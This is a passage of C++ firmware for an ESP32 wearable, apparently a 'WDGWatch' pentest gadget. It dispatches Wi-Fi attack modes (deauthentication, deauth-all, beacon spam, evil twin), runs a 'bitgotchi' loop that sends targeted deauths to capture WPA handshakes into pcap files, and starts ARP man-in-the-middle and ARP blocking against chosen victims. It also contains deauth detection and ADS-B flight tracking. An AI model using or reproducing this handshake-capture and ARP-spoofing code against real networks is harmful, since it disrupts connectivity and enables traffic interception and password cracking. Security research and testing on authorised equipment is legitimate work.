        flag_beacon_spam   = req_beacon;
        flag_evil_twin     = req_et;
        flag_arp_scan      = req_arp;
        flag_ip_sniff      = req_ip;
        flag_adsb_track    = req_adsb;
    }

    if (state == RECON_IDLE) {
        if (flag_wifi_scan) {
            flag_wifi_scan = false;
            start_wifi_scan();
            return;
        }
        if (flag_ble_scan) {
            flag_ble_scan = false;
            start_ble_scan();
            return;
        }
        if (flag_deauth) {
            flag_deauth = false;
            start_deauth();
            return;
        }
        if (flag_deauth_all) {
            flag_deauth_all = false;
            start_deauth_all();
            return;
        }
        if (flag_sniffer) {
            flag_sniffer = false;
            start_sniffer(sniffer_channel);
            return;
        }
        if (flag_deauth_detect) {
            flag_deauth_detect = false;
            start_deauth_detect();
            return;
        }
        if (flag_beacon_spam) {
            flag_beacon_spam = false;
            start_beacon_spam();
            return;
        }
        if (flag_evil_twin) {
            flag_evil_twin = false;
            start_evil_twin_server();
            return;
        }
        if (flag_arp_scan) {
            flag_arp_scan = false;
            start_arp_scan();
            return;
        }
        if (flag_ip_sniff) {
            flag_ip_sniff = false;
            start_ip_sniff();
            return;
        }
        if (flag_adsb_track) {
            flag_adsb_track = false;
            start_adsb_track();
            return;
        }
    }

    switch (state) {
        case RECON_WIFI_SCANNING:
            poll_wifi_scan();
            break;
        case RECON_BLE_SCANNING:
            poll_ble_scan();
            break;
        case RECON_DEAUTH_SENDING:
            poll_deauth();
            break;
        case RECON_DEAUTH_ALL:
            poll_deauth_all();
            break;
        case RECON_SNIFFING:
            poll_sniffer();
            break;
        case RECON_DEAUTH_DETECTING:
            poll_sniffer();
            break;
        case RECON_BEACON_SPAMMING:
            poll_beacon_spam();
            break;
        case RECON_EVIL_TWIN:
            poll_evil_twin();
            break;
        case RECON_ARP_SCANNING:
            poll_arp_scan();
            break;
        case RECON_IP_SNIFFING:
            poll_ip_sniff();
            break;
        case RECON_ADSB_TRACKING:
            poll_adsb_track();
            break;
        default:
            break;
    }

    if (flag_bitgotchi_start) {
        flag_bitgotchi_start = false;
        was_web_server_active = web_server_is_active();
        if (was_web_server_active) {
            web_server_stop();
        }
        bitgotchi_active = true;
        bitgotchi_friends = 0;
        bitgotchi_handshakes = 0;
        bitgotchi_ch_idx = 0;
        bitgotchi_hop_ms = 0;
        bitgotchi_beacon_ms = 0;
        bitgotchi_ap_count = 0;
        memset(bitgotchi_aps, 0, sizeof(bitgotchi_aps));
        snprintf(bitgotchi_last_event, sizeof(bitgotchi_last_event), "Started.");
        bitgotchi_new_event = true;
        WiFi.mode(WIFI_AP_STA);
        esp_wifi_set_promiscuous(true);
        esp_wifi_set_promiscuous_rx_cb(promisc_cb);
        esp_wifi_set_channel(bitgotchi_channels[0], WIFI_SECOND_CHAN_NONE);
        Serial.println("[BITGOTCHI] Started");
    }

    if (flag_bitgotchi_stop) {
        flag_bitgotchi_stop = false;
        bitgotchi_active = false;
        esp_wifi_set_promiscuous_rx_cb(nullptr);
        esp_wifi_set_promiscuous(false);
        vTaskDelay(pdMS_TO_TICKS(100));

        WiFi.softAPdisconnect(true);
        WiFi.disconnect(false);
        vTaskDelay(pdMS_TO_TICKS(100));

        snprintf(bitgotchi_last_event, sizeof(bitgotchi_last_event), "Stopped.");
        Serial.println("[BITGOTCHI] Stopped");
        if (was_web_server_active) {
            web_server_init();
        } else {
            WiFi.mode(WIFI_OFF);
        }
    }

    if (bitgotchi_active) {
        uint32_t now = millis();

        if (now - bitgotchi_hop_ms > 300) {
            bitgotchi_hop_ms = now;
            bitgotchi_ch_idx = (bitgotchi_ch_idx + 1) % 13;
            esp_wifi_set_channel(bitgotchi_channels[bitgotchi_ch_idx], WIFI_SECOND_CHAN_NONE);
        }

        if (now - bitgotchi_beacon_ms > 5000) {
            bitgotchi_beacon_ms = now;
            bitgotchi_send_pwngrid_beacon();
        }

        if (eapol_pending) {
            eapol_pending = false;
            char bssid_str[18];
            snprintf(bssid_str, sizeof(bssid_str),
                "%02X-%02X-%02X-%02X-%02X-%02X",
                eapol_frame_buf[10], eapol_frame_buf[11], eapol_frame_buf[12],
                eapol_frame_buf[13], eapol_frame_buf[14], eapol_frame_buf[15]);
            bitgotchi_write_pcap(bssid_str, eapol_frame_buf, eapol_frame_len);
            snprintf(bitgotchi_last_event, sizeof(bitgotchi_last_event),
                     "PCAP Saved! BSSID:%s", bssid_str);
            bitgotchi_new_event = true;
            Serial.printf("[BITGOTCHI] Handshake captured & saved: %s\n", bssid_str);

            if (bitgotchi_mode == BITGOTCHI_HYBRID) {
                for (int i = 0; i < bitgotchi_target_count; i++) {
                    char t_bssid[18];
                    snprintf(t_bssid, sizeof(t_bssid),
                        "%02X-%02X-%02X-%02X-%02X-%02X",
                        bitgotchi_targets[i].bssid[0], bitgotchi_targets[i].bssid[1],
                        bitgotchi_targets[i].bssid[2], bitgotchi_targets[i].bssid[3],
                        bitgotchi_targets[i].bssid[4], bitgotchi_targets[i].bssid[5]);
                    if (strcmp(t_bssid, bssid_str) == 0) {
                        bitgotchi_targets[i].handshake_captured = true;
                        break;
                    }
                }
            }
        }

        if (bitgotchi_mode == BITGOTCHI_HYBRID && bitgotchi_new_assoc_pending) {
            bitgotchi_new_assoc_pending = false;
            uint8_t snap_bssid[6], snap_client[6];
            memcpy(snap_bssid,  pending_assoc_bssid,  6);
            memcpy(snap_client, pending_assoc_client, 6);

            int target_idx = -1;
            for (int i = 0; i < bitgotchi_target_count; i++) {
                if (memcmp(bitgotchi_targets[i].bssid, snap_bssid, 6) == 0 &&
                    memcmp(bitgotchi_targets[i].client, snap_client, 6) == 0) {
                    target_idx = i;
                    break;
                }
            }
            if (target_idx < 0 && bitgotchi_target_count < BITGOTCHI_MAX_TARGETS) {
                target_idx = bitgotchi_target_count++;
                memcpy(bitgotchi_targets[target_idx].bssid,  snap_bssid,  6);
                memcpy(bitgotchi_targets[target_idx].client, snap_client, 6);
                bitgotchi_targets[target_idx].last_deauth_ms     = 0;
                bitgotchi_targets[target_idx].handshake_captured = false;
            }

            if (target_idx >= 0) {
                BitgotchiTarget& t = bitgotchi_targets[target_idx];
                bool cooldown_ok = (now - t.last_deauth_ms) >= BITGOTCHI_HYBRID_COOLDOWN_MS;
                if (!t.handshake_captured && cooldown_ok) {
                    t.last_deauth_ms = now;
                    bitgotchi_send_targeted_deauth(t.bssid, t.client);
                    Serial.printf("[BITGOTCHI][HYBRID] Targeted deauth: %02X:%02X:%02X:%02X:%02X:%02X\n",
                        t.bssid[0], t.bssid[1], t.bssid[2],
                        t.bssid[3], t.bssid[4], t.bssid[5]);
                    snprintf(bitgotchi_last_event, sizeof(bitgotchi_last_event),
                             "[H] Deauth sent, waiting HS...");
                    bitgotchi_new_event = true;
                }
            }
        }

        if (bitgotchi_new_ap_pending) {
            bitgotchi_new_ap_pending = false;
            snprintf(bitgotchi_last_event, sizeof(bitgotchi_last_event),
                     "New AP: %s (Total: %d)", bitgotchi_pending_ssid, bitgotchi_ap_count);
        }
    }

    if (deauth_log_pending) {
        deauth_log_pending = false;
        int idx = (deauth_log_index - 1 + MAX_DEAUTH_EVENTS) % MAX_DEAUTH_EVENTS;
        DeauthEvent *ev = &deauth_log[idx];
        DeauthEventExt *evx = &deauth_log_ext[idx];
        Serial.printf("[DEAUTH] Src: %02X:%02X:%02X:%02X:%02X:%02X -> Dst: %02X:%02X:%02X:%02X:%02X:%02X (BSSID: %02X:%02X:%02X:%02X:%02X:%02X) Subtype: 0x%02X CH:%d RSSI:%d ~%.1fm [%s]\n",
            ev->src[0], ev->src[1], ev->src[2], ev->src[3], ev->src[4], ev->src[5],
            ev->dst[0], ev->dst[1], ev->dst[2], ev->dst[3], ev->dst[4], ev->dst[5],
            ev->bssid[0], ev->bssid[1], ev->bssid[2], ev->bssid[3], ev->bssid[4], ev->bssid[5],
            ev->subtype, evx->channel, evx->rssi, evx->est_distance_m, evx->vendor);
        if (evx->suspect_mac[0] != '\0') {
            Serial.printf("[DEAUTH] Suspect Device: %s (via %s)\n",
                evx->suspect_mac, evx->suspect_type);
        }

        attacker_log_write_event(evx);
    }
}

static void start_adsb_track(void) {
    adsb_has_aircraft = false;
    adsb_last_flight_route[0] = '\0';
    adsb_last_flight_code[0] = '\0';
    adsb_aircraft_count = 0;
    memset(adsb_aircraft_list, 0, sizeof(adsb_aircraft_list));

    was_web_server_active = web_server_is_active();
    if (was_web_server_active) {
        web_server_stop();
    }

    if (NimBLEDevice::isInitialized() && !ble_uart_is_active()) {
        if (NimBLEDevice::getScan()->isScanning()) NimBLEDevice::getScan()->stop();
        NimBLEDevice::deinit(true);
    }

    WiFi.setSleep(false);

    if (WiFi.status() == WL_CONNECTED) {
        adsb_waiting_wifi = false;
        strncpy(adsb_status_str, "Connected. Fetching data...", sizeof(adsb_status_str)-1);
        adsb_last_poll_ms = millis() - 10000;
    } else {
        time_sync_load_networks();
        int nc = time_sync_get_saved_network_count();
        String ssid = "", pass = "";
        bool hidden = false;
        bool found_valid = false;
        for (int i = 0; i < nc; i++) {
            String s, p;
            bool h;
            if (time_sync_get_saved_network(i, s, p, h)) {
                if (s.length() > 0 && s != "YourSSID") {
                    ssid = s;
                    pass = p;
                    hidden = h;
                    found_valid = true;
                    break;
                }
            }
        }

        WiFi.mode(WIFI_STA);
        if (found_valid) {
            Serial.printf("[ADSB] Connecting to '%s'...\n", ssid.c_str());
            snprintf(adsb_status_str, sizeof(adsb_status_str), "Connecting to %s...", ssid.c_str());
            if (hidden)
                WiFi.begin(ssid.c_str(), pass.c_str(), 0, nullptr, true);
            else
                WiFi.begin(ssid.c_str(), pass.c_str());
        } else {
            Serial.println("[ADSB] No custom saved network, auto-connecting...");
            strncpy(adsb_status_str, "Connecting (Auto)...", sizeof(adsb_status_str)-1);
            WiFi.begin();
        }
        adsb_waiting_wifi = true;
        adsb_wifi_start_ms = millis();
    }
    state = RECON_ADSB_TRACKING;
}

static void fetch_adsb_route(const char* flight) {
    if (!flight || strlen(flight) == 0 || strcmp(flight, "N/A") == 0) {
        return;
    }
    if (strcmp(flight, adsb_last_flight_code) == 0) {
        return;
    }

    strncpy(adsb_last_flight_code, flight, sizeof(adsb_last_flight_code)-1);
    adsb_last_flight_route[0] = '\0';

    JsonDocument requestDoc;
    JsonArray planes = requestDoc["planes"].to<JsonArray>();
    JsonObject plane = planes.add<JsonObject>();
    plane["callsign"] = flight;
    plane["lat"] = 0;
    plane["lng"] = 0;
    String requestBody;
    serializeJson(requestDoc, requestBody);

    WiFiClientSecure client;
    client.setInsecure();
    client.setTimeout(15000);
    client.setHandshakeTimeout(15);
    HTTPClient http;
    http.setTimeout(6000);
    http.useHTTP10(true);
    http.begin(client, "https://api.adsb.lol/api/0/routeset");
    http.setUserAgent("WDGWatch-Scanner/1.0 (sacriphanius@github)");
    http.addHeader("Content-Type", "application/json");
    int httpCode = http.POST(requestBody);
    if (httpCode == HTTP_CODE_OK) {
        JsonDocument responseDoc;
        DeserializationError error = deserializeJson(responseDoc, http.getStream());
        if (!error && responseDoc.is<JsonArray>() && responseDoc.as<JsonArray>().size() > 0) {
            JsonObject flightInfo = responseDoc[0];
            if (flightInfo.containsKey("_airport_codes_iata")) {
                String routeStr = flightInfo["_airport_codes_iata"].as<String>();
                strncpy(adsb_last_flight_route, routeStr.c_str(), sizeof(adsb_last_flight_route)-1);
            }
        }
    }
    http.end();
}

static float calculate_distance(double lat1, double lon1, double lat2, double lon2) {
    double dLat = (lat2 - lat1) * M_PI / 180.0;
    double dLon = (lon2 - lon1) * M_PI / 180.0;
    double rLat1 = lat1 * M_PI / 180.0;
    double rLat2 = lat2 * M_PI / 180.0;
    double a = sin(dLat/2) * sin(dLat/2) +
               sin(dLon/2) * sin(dLon/2) * cos(rLat1) * cos(rLat2);
    double c = 2 * atan2(sqrt(a), sqrt(1-a));
    return 6371.0 * c;
}

static float calculate_bearing(double lat1, double lon1, double lat2, double lon2) {
    double lat1_rad = lat1 * M_PI / 180.0;
    double lat2_rad = lat2 * M_PI / 180.0;
    double lon_diff_rad = (lon2 - lon1) * M_PI / 180.0;
    double y = sin(lon_diff_rad) * cos(lat2_rad);
    double x = cos(lat1_rad) * sin(lat2_rad) - sin(lat1_rad) * cos(lat2_rad) * cos(lon_diff_rad);
    double bearing_rad = atan2(y, x);
    double bearing_deg = bearing_rad * 180.0 / M_PI;
    if (bearing_deg < 0) {
        bearing_deg += 360.0;
    }
    return (float)bearing_deg;
}

static void poll_adsb_track(void) {
    uint32_t now = millis();

    if (adsb_waiting_wifi) {
        wl_status_t st = WiFi.status();
        if (st == WL_CONNECTED) {
            adsb_waiting_wifi = false;
            WiFi.setSleep(false);
            strncpy(adsb_status_str, "Connected. Fetching data...", sizeof(adsb_status_str)-1);
            adsb_last_poll_ms = now - 10000;
        } else if (now - adsb_wifi_start_ms > ARP_WIFI_TIMEOUT_MS) {
            Serial.println("[ADSB] WiFi connection timeout, aborting");
            strncpy(adsb_status_str, "WiFi Timeout", sizeof(adsb_status_str)-1);
            adsb_waiting_wifi = false;
            WiFi.setSleep(true);
            WiFi.disconnect(false);
            if (was_web_server_active) {
                web_server_init();
            } else {
                WiFi.mode(WIFI_OFF);
            }
            state = RECON_IDLE;
            return;
        }
        return;
    }

    if (WiFi.status() != WL_CONNECTED) {
        strncpy(adsb_status_str, "WiFi Disconnected", sizeof(adsb_status_str)-1);
        adsb_has_aircraft = false;
        return;
    }

    if (now - adsb_last_poll_ms < 5000) return;
    adsb_last_poll_ms = now;

    String payload;
    int httpCode = -1;
    char tls_err[64] = "";
    {
        WiFiClientSecure client;
        client.setInsecure();
        client.setTimeout(15000);
        client.setHandshakeTimeout(15);
        HTTPClient http;
        http.setTimeout(10000);
        http.useHTTP10(true);
        char url[128];
        snprintf(url, sizeof(url), "https://api.adsb.lol/v2/closest/%.6f/%.6f/50", adsb_target_lat, adsb_target_lon);
        if (http.begin(client, url)) {
            http.setUserAgent("WDGWatch-Scanner/1.0 (sacriphanius@github)");
            httpCode = http.GET();
            if (httpCode == HTTP_CODE_OK) {
                payload = http.getString();
            } else {
                client.lastError(tls_err, sizeof(tls_err));
            }
            http.end();
        }
        Serial.printf("[ADSB] GET %s -> %d (heap=%lu err=%s)\n", url, httpCode, (unsigned long)ESP.getFreeHeap(), tls_err);
    }

    if (httpCode == HTTP_CODE_OK) {
        JsonDocument doc;
        DeserializationError error = deserializeJson(doc, payload);
        if (error) {
            Serial.printf("[ADSB] JSON err: %s (len=%u)\n", error.c_str(), (unsigned)payload.length());
            adsb_aircraft_count = 0;
            adsb_has_aircraft = false;
            snprintf(adsb_status_str, sizeof(adsb_status_str), "JSON Err: %s", error.c_str());
        } else if (doc["ac"].is<JsonArray>()) {
            JsonArray ac_array = doc["ac"].as<JsonArray>();
            int count = 0;
            bool new_haptic_triggered = false;

            AdsbAircraft temp_list[MAX_ADSB_AIRCRAFT];
            memset(temp_list, 0, sizeof(temp_list));

            for (size_t i = 0; i < ac_array.size() && count < MAX_ADSB_AIRCRAFT; i++) {
                JsonObject ac_obj = ac_array[i];
                AdsbAircraft &ac = temp_list[count];

                String flight = ac_obj["flight"] | "";
                flight.trim();
                if (flight.length() == 0) {
                    flight = ac_obj["r"] | "N/A";
                    flight.trim();
                }

                bool is_new = true;
                for (int j = 0; j < adsb_aircraft_count; j++) {
                    if (strcmp(adsb_aircraft_list[j].flight, flight.c_str()) == 0) {
                        is_new = false;
                        break;
                    }
                }

                strncpy(ac.flight, flight.c_str(), sizeof(ac.flight)-1);
                ac.flight[sizeof(ac.flight)-1] = '\0';

                String reg = ac_obj["r"] | "N/A";
                strncpy(ac.reg, reg.c_str(), sizeof(ac.reg)-1);
                ac.reg[sizeof(ac.reg)-1] = '\0';

                String type = ac_obj["t"] | "N/A";
                strncpy(ac.type, type.c_str(), sizeof(ac.type)-1);
                ac.type[sizeof(ac.type)-1] = '\0';

                ac.alt_baro = ac_obj["alt_baro"] | 0;
                ac.gs = ac_obj["gs"] | 0.0f;
                ac.true_heading = ac_obj["true_heading"] | 0.0f;
                ac.baro_rate = ac_obj["baro_rate"] | 0;

                String squawk = ac_obj["squawk"] | "----";
                strncpy(ac.squawk, squawk.c_str(), sizeof(ac.squawk)-1);
                ac.squawk[sizeof(ac.squawk)-1] = '\0';

                String emergency = ac_obj["emergency"] | "none";
                strncpy(ac.emergency, emergency.c_str(), sizeof(ac.emergency)-1);
                ac.emergency[sizeof(ac.emergency)-1] = '\0';

                double ac_lat = ac_obj["lat"] | 0.0;
                double ac_lon = ac_obj["lon"] | 0.0;
                ac.distance = calculate_distance(adsb_target_lat, adsb_target_lon, ac_lat, ac_lon);
                ac.bearing = calculate_bearing(adsb_target_lat, adsb_target_lon, ac_lat, ac_lon);

                if (count == 0 && is_new) {
                    fetch_adsb_route(ac.flight);
                    if (strlen(adsb_last_flight_route) > 0) {
                        strncpy(ac.route, adsb_last_flight_route, sizeof(ac.route)-1);
                    } else {
                        strncpy(ac.route, "N/A", sizeof(ac.route)-1);
                    }
                } else {
                    strncpy(ac.route, "N/A", sizeof(ac.route)-1);
                }
                ac.route[sizeof(ac.route)-1] = '\0';

                if (is_new && !new_haptic_triggered) {
                    new_haptic_triggered = true;
                    if (strcmp(ac.squawk, "7500") == 0 ||
                        strcmp(ac.squawk, "7600") == 0 ||
                        strcmp(ac.squawk, "7700") == 0) {
                        haptic_alarm();
                    } else {
                        haptic_success();
                    }
                }

                String hex_str = ac_obj["hex"] | ac_obj["icao"] | "";
                if (hex_str.length() == 0) hex_str = ac.flight;
                wars_sync_log_aircraft(hex_str.c_str(), ac.flight, ac_lat, ac_lon, ac.alt_baro, (int)ac.gs, (int)ac.true_heading);

                count++;
            }

            adsb_aircraft_count = count;
            memcpy(adsb_aircraft_list, temp_list, sizeof(adsb_aircraft_list));
            adsb_has_aircraft = (count > 0);

            if (adsb_has_aircraft) {
                strncpy(adsb_status_str, "Tracking...", sizeof(adsb_status_str)-1);
            } else {
                strncpy(adsb_status_str, "No aircraft nearby", sizeof(adsb_status_str)-1);
            }
        } else {
            adsb_aircraft_count = 0;
            adsb_has_aircraft = false;
            strncpy(adsb_status_str, "No aircraft nearby", sizeof(adsb_status_str)-1);
        }
    } else {
        adsb_aircraft_count = 0;
        adsb_has_aircraft = false;
        if (tls_err[0]) {
            snprintf(adsb_status_str, sizeof(adsb_status_str), "API %d: %s", httpCode, tls_err);
        } else {
            snprintf(adsb_status_str, sizeof(adsb_status_str), "API Error: %d", httpCode);
        }
    }
}

void recon_request_adsb_track(double lat, double lon, const char* name) {
    adsb_target_lat = lat;
    adsb_target_lon = lon;
    if (name) {
        strncpy(adsb_airport_name_str, name, sizeof(adsb_airport_name_str)-1);
    } else {
        adsb_airport_name_str[0] = '\0';
    }
    flag_adsb_track = true;
}

bool recon_is_adsb_tracking(void) {
    return state == RECON_ADSB_TRACKING;
}

bool recon_adsb_has_aircraft(void) {
    return adsb_has_aircraft;
}

const AdsbAircraft* recon_get_adsb_aircraft(int idx) {
    if (idx >= 0 && idx < adsb_aircraft_count) {
        return &adsb_aircraft_list[idx];
    }
    return nullptr;
}

int recon_get_adsb_aircraft_count(void) {
    return adsb_aircraft_count;
}

const char* recon_get_adsb_status(void) {
    return adsb_status_str;
}

static void parse_mac_str(const char* mac_str, uint8_t* out) {
    unsigned int v[6] = {0, 0, 0, 0, 0, 0};
    sscanf(mac_str, "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]);
    for (int i = 0; i < 6; i++) out[i] = (uint8_t)v[i];
}

static void parse_ip_str(const char* ip_str, uint8_t* out) {
    unsigned int v[4] = {0, 0, 0, 0};
    sscanf(ip_str, "%u.%u.%u.%u", &v[0], &v[1], &v[2], &v[3]);
    for (int i = 0; i < 4; i++) out[i] = (uint8_t)v[i];
}

void recon_request_arp_mitm(const char* victim_ip,  const char* victim_mac,
                             const char* gateway_ip, const char* gateway_mac) {
    ArpMitmConfig cfg;
    parse_ip_str(victim_ip,   cfg.victim_ip);
    parse_mac_str(victim_mac, cfg.victim_mac);
    parse_ip_str(gateway_ip,  cfg.gateway_ip);
    parse_mac_str(gateway_mac, cfg.gateway_mac);

    int idx = 1;
    instance.lockSPI(portMAX_DELAY);
    while (idx < 1000) {
        snprintf(cfg.save_path, sizeof(cfg.save_path), "/arplog/cap_%03d.pcap", idx);
        if (!SD.exists(cfg.save_path)) break;
        idx++;
    }
    instance.unlockSPI();

    was_web_server_active = web_server_is_active();
    if (was_web_server_active) {
        Serial.println("[MITM] Stopping web server before MITM start");
        web_server_stop();
        vTaskDelay(pdMS_TO_TICKS(200));
    }

    arp_mitm_start(cfg);
}

void recon_stop_arp_mitm(void) {
    arp_mitm_stop();

    if (was_web_server_active) {
        Serial.println("[MITM] Restoring web server after MITM stop");
        vTaskDelay(pdMS_TO_TICKS(200));
        web_server_init();
        was_web_server_active = false;
    } else {
        WiFi.disconnect(false);
        WiFi.mode(WIFI_OFF);
    }
}

bool recon_is_arp_mitm_active(void) {
    return arp_mitm_is_active();
}

void recon_arp_mitm_get_stats(ArpMitmStats* out) {
    arp_mitm_get_stats(out);
}

void recon_request_arp_block(const char* victim_ip, const char* victim_mac,
                              const char* gateway_ip, const char* gateway_mac) {
    ArpMitmConfig cfg;
    memset(&cfg, 0, sizeof(cfg));

    sscanf(victim_ip,  "%hhu.%hhu.%hhu.%hhu",
           &cfg.victim_ip[0],  &cfg.victim_ip[1],
           &cfg.victim_ip[2],  &cfg.victim_ip[3]);
    sscanf(gateway_ip, "%hhu.%hhu.%hhu.%hhu",
           &cfg.gateway_ip[0], &cfg.gateway_ip[1],
           &cfg.gateway_ip[2], &cfg.gateway_ip[3]);

    unsigned int m[6];
    if (sscanf(victim_mac, "%x:%x:%x:%x:%x:%x",
               &m[0],&m[1],&m[2],&m[3],&m[4],&m[5]) == 6)
        for (int i=0;i<6;i++) cfg.victim_mac[i]=(uint8_t)m[i];
    if (sscanf(gateway_mac,"%x:%x:%x:%x:%x:%x",
               &m[0],&m[1],&m[2],&m[3],&m[4],&m[5]) == 6)
        for (int i=0;i<6;i++) cfg.gateway_mac[i]=(uint8_t)m[i];

    arp_block_start(cfg);
}

void recon_stop_arp_block(void) {
    arp_block_stop();
}

bool recon_is_arp_block_active(void) {
    return arp_block_is_active();
}

void recon_request_arp_block_grp(const ArpBlockTarget* targets, int count,
                                  const char* gateway_ip, const char* gateway_mac) {
    uint8_t gw_ip[4]  = {0};
    uint8_t gw_mac[6] = {0};

    sscanf(gateway_ip, "%hhu.%hhu.%hhu.%hhu",
           &gw_ip[0], &gw_ip[1], &gw_ip[2], &gw_ip[3]);

    unsigned int m[6];
    if (sscanf(gateway_mac, "%x:%x:%x:%x:%x:%x",
               &m[0],&m[1],&m[2],&m[3],&m[4],&m[5]) == 6)
        for (int i = 0; i < 6; i++) gw_mac[i] = (uint8_t)m[i];

    arp_block_grp_start(targets, count, gw_ip, gw_mac);
}

void recon_stop_arp_block_grp(void) {
    arp_block_grp_stop();
}

bool recon_is_arp_block_grp_active(void) {
    return arp_block_grp_is_active();
}

int recon_arp_block_grp_count(void) {
    return arp_block_grp_count();
}

uint32_t recon_arp_block_grp_tx_count(void) {
    return arp_block_grp_tx_count();
}

